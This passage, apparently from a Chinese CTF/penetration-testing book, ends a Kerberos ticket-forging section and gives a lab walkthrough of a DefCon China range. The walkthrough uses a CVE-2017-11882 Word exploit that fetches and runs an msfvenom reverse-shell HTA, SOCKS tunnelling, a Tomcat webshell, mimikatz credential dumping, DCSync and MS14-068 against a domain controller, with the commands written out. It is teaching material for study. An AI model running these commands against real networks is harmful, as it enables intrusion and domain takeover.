mimikatz kerberos::golden /user:slivertest /domain:scanf.com /sid:S-1-5-21-2256421489-3054245480-2050417719 /target:DC.scanf.com /sid:S-1-5-21-2256421489-3054245480-2050417719 rc4:83799921ccee1abbdeac4e9070614e7 /service:cifs /ptt
```

结果如图 12.68 所示。成功导入后，你现在可以成功访问域控制器上的文件共享，如图 12.69 所示。

![Fig. 12.68](img/506531_1_En_12_Fig68_HTML.png)

**图 12.68**

结果

![Fig. 12.69](img/506531_1_En_12_Fig69_HTML.png)

**图 12.69**

结果

你也可以通过银票访问域控制器上的 LDAP 服务来获取 `krbtgt` 哈希以生成金票（Golden Ticket），只需将 `/service` 的名称更改为 LDAP，生成并导入票据，如图 12.70 所示。

![Fig. 12.70](img/506531_1_En_12_Fig70_HTML.png)

**图 12.70**

结果

读者可以自行测试（在生成 LDAP 服务票据之前清除先前生成的 CIFS 服务票据），看看此时是否可以访问域控制器的文件共享服务。

然后可以通过 `mimikatz` 成功获取 `krbtgt` 账户信息（结果见图 12.71）。

![Fig. 12.71](img/506531_1_En_12_Fig71_HTML.png)

**图 12.71**

结果

```
mimikatz "lsadump::dcsync /domain:scanf.com /user:krbtgt"
```

*   参考网页：[`adsecurity.org/?p=2011`](https://adsecurity.org/?p=2011)、[`adsecurity.org/?p=1640`](https://adsecurity.org/?p=1640)、https://adsecurity.org/?p=1515

## 12.6 实践中的渗透测试挑战

CTF 渗透挑战与真实渗透测试最明显的区别在于，CTF 中必然存在解决方案，并且在解决挑战过程中的每一条信息都至关重要，包括电子邮件、链接、网站上的文章等。因此，参赛者需要紧跟出题者的思路，并密切关注题目中透露的信息。

下面，我将向你介绍一些我过去遇到的 CTF 挑战，但由于挑战环境已不复存在，我将不会深入细节。

### 12.6.1 DefCon China 射击场题目

整个挑战的解题过程如图 12.72 所示。

![Fig. 12.72](img/506531_1_En_12_Fig72_HTML.png)

**图 12.72**

整个挑战的解题过程

1.  Wordpress

打开 `192.168.1.2` 是一个 Wordpress 应用，首先我使用 `wpscan` 扫描其插件、账户密码爆破，发现密码是 `admin/admin`，但通过爆破，我还发现该计算机的 SSH 账户密码是 `root/admin`，从而获得了第一个 flag，如图 12.73 所示。

![Fig. 12.73](img/506531_1_En_12_Fig73_HTML.png)

**图 12.73**

获取 flag

2.  Word 文档钓鱼

在 Apache 的配置中，可以发现存在端口 `8000`，其 Web 路径是 Wordpress 下的上传文件目录，配置如图 12.74 所示。

![Fig. 12.74](img/506531_1_En_12_Fig74_HTML.png)

**图 12.74**

配置

从 HTTP 日志中观察到，有一个 bot 会不时地请求 `report.doc`，如图 12.75 所示。我们尝试使用 `CVE-2017-11882` 攻击该 bot，成功了，步骤如下。

![Fig. 12.75](img/506531_1_En_12_Fig75_HTML.png)

**图 12.75**

结果

使用 `CVE-2017-11882` 的尝试成功，步骤如下。

(1) 由于比赛的内网环境，我们很难获取后门，因此需要先使用 `ssh` 进行端口转发，并使用运行 Wordpress 网站的机器 `192.168.1.2` 作为跳板。

```
ssh -CfNg -R 13339:127.0.0.1:13338 root@192.168.1.2
```

(2) 使用 `msfvenom` 生成一个 HTA 恶意文件，这是一个后门程序，将尝试连接到我们的服务器，结合前面描述的端口转发。当受害者启动恶意文件时，它首先连接到 `192.168.1.2` 的端口 `13339`，然后通过 `192.168.1.2` 的端口转发将流量转发到攻击者的端口 `13338`。

```
msfvenom -p windows/meterpreter/reverse_tcp lhost=192.168.1.2 lport=13339 -f hta-psh -o a.hta
```

(3) 使用 Exp 生成恶意 DOC 文件。

```
python CVE-2017-11882.py -c "mshta http://192.168.1.2:8000/a.hta" -o test.doc
```

(4) 让 `metasploit` 在端口 `13338` 上监听。

```
use multi/handler
set payload windows/meterpreter/reverse_tcp
set LHOST 0.0.0.0
set LPORT 13338
exploit -j
```

利用成功，导致来自 `192.168.2.1/24` 网段的后门连接，即来自 `192.168.2.114` 的连接，如图 12.76 所示。

![Fig. 12.76](img/506531_1_En_12_Fig76_HTML.png)

**图 12.76**

结果

你可以在 C 盘的根目录中找到 flag 文件，如图 12.77 所示。

![Fig. 12.77](img/506531_1_En_12_Fig77_HTML.png)

**图 12.77**

获取 flag

3.  Tomcat

由于你只有 `192.168.2.114` 机器，你可以使用它来进一步探索内网以提升权限。

(1) 添加路由，以便你可以通过 `Metasploit` 访问 `192.168.2.1/24` 计算机。

```
run autoroute -s 192.168.2.1/24
```

(2) 执行端口扫描。

```
use auxiliary/scanner/portscan/tcp
set PORTS 3389,445,22,80,8080
set RHOSTS 192.168.2.1/24
set THREADS 50
exploit
```

`metasploit` 是一个 `Socks4` 代理，速度非常慢，因此建议使用 `Earthworm`。

(3) 上传 `Earthworm` 程序。

```
meterpreter > upload /media/psf/Home/ew.exe c:/Users/RTF/Desktop/
```

(4) 在 `192.168.1.2`（wordpress）上启动一个监听端口 `10080` 的代理。

```
./ew_for_linux64 -s rcsocks -l 10080 -e 8881
```

(5) 将 IP 地址为 `192.168.2.114` 的节点连接到位于 `192.168.1.2` 的跳板。

```
C:/Users/RTF/Desktop/ew.exe -s rssocks -d 192.168.1.2 -e 8881
```

最后，所有通过 `192.168.1.2:10080` 的流量都将被代理到其内网。




通过对内网进行渗透测试，我们发现 `192.168.2.104` 开放了端口 `80` 和 `8080`，其中 `8080` 端口运行的是 `Tomcat`，其默认密码为 `tomcat/tomcat`。随后，我们部署了 war 包以获取具有 root 权限的 webshell，并在根目录下找到了一个 flag，参见图 12.78。
![](img/506531_1_En_12_Fig78_HTML.png)

图 12.78

获取 flag

对 `192.168.2.104` 进行信息收集，在 `/var/www/html/inc/config.php` 文件中发现了 MySQL 连接信息。

```
$DB=new MyDB(“127.0.0.1”,”mail”,”mail123456”,”my_mail”);
```

通过查询数据库，发现内网中一台计算机的密码为 `admin@test.COM`，如图 12.79 所示。
![](img/506531_1_En_12_Fig79_HTML.png)

图 12.79

获取提示

1.  4.

    Windows PC

我们可以使用 `metasploit` 中的 `smb_login` 模块来爆破账户密码，发现 `192.168.2.112` 可以成功登录，参见图 12.80。
![](img/506531_1_En_12_Fig80_HTML.png)

图 12.80

结果

为了方便，这里转发了端口 `3389` 进行登录，随后以管理员权限建立了后门连接并使其运行，参见图 12.81。
![](img/506531_1_En_12_Fig81_HTML.png)

图 12.81

结果

1.  5.

    攻击 Windows 域控制器

通过列出进程，发现了一个由域用户 `AD\PC` 启动的进程，参见图 12.82。
![](img/506531_1_En_12_Fig82_HTML.png)

图 12.82

结果

因此我们尝试使用 `mimikatz` 捕获其密码，发现其密码也是 `admin@test.COM`，参见图 12.83。
![](img/506531_1_En_12_Fig83_HTML.png)

图 12.83

结果

`net user` 命令可以让你看到 `PC` 用户只是一个普通的域用户，如图 12.84 所示。
![](img/506531_1_En_12_Fig84_HTML.png)

图 12.84

结果

`net view` 发现了 `AD` 域下的一些计算机，由于备注非常明显，你可以找到域控制器是 `\crDC`，参见图 12.85。
![](img/506531_1_En_12_Fig85_HTML.png)

图 12.85

结果

执行 `ms14-068` 漏洞利用来攻击域控制器。
https://github.com/abatchy17/WindowsExploits/tree/master/MS14-068

你可以使用以下命令发起攻击。
```
ms14-068.exe -u Domain member@domain -s Domain member sid -d Domain controller address -p Domain member password
```
```
MS14-068.exe -u pc@ad.com -s S-1-5-21-2251846888-1669908150-1970748206-1116 -d 192.168.2.10 -p admin@test.COM
```

域成员的 sid 是通过迁移到 `AD\PC` 用户启动的进程获得的，如图 12.86 所示。
![](img/506531_1_En_12_Fig86_HTML.png)

图 12.86

结果

使用 `mimikatz` 清除凭据。
```
mimikatz.exe “kerberos::purge” “kerberos::list” “exit”
```

注入伪造的凭据。
```
mimikatz.exe “kerberos::ptc TGT_pc@ad.com.ccache”
```

最后，你可以直接登录域控制器并获取 flag，参见图 12.87。
![](img/506531_1_En_12_Fig87_HTML.png)

图 12.87

获取 flag

## 12.7 总结

本章介绍了如何为 Windows 和 Linux 上的常见漏洞构建渗透测试环境，如何利用常见漏洞及其部分原理；通过一些场景演示了一些攻击技术，并通过历史竞赛挑战的案例拓展了你的视野。然而，在掌握了这些渗透基础知识后，参赛者仍需自行获取更多知识，才能在真实环境中熟练运用。同时，我们也在 `N1BOOK` 平台上提供了一套虚拟目标，供读者下载并在本地练习。

本书的技术章节到此结束，希望读者在阅读本书后能有所收获。
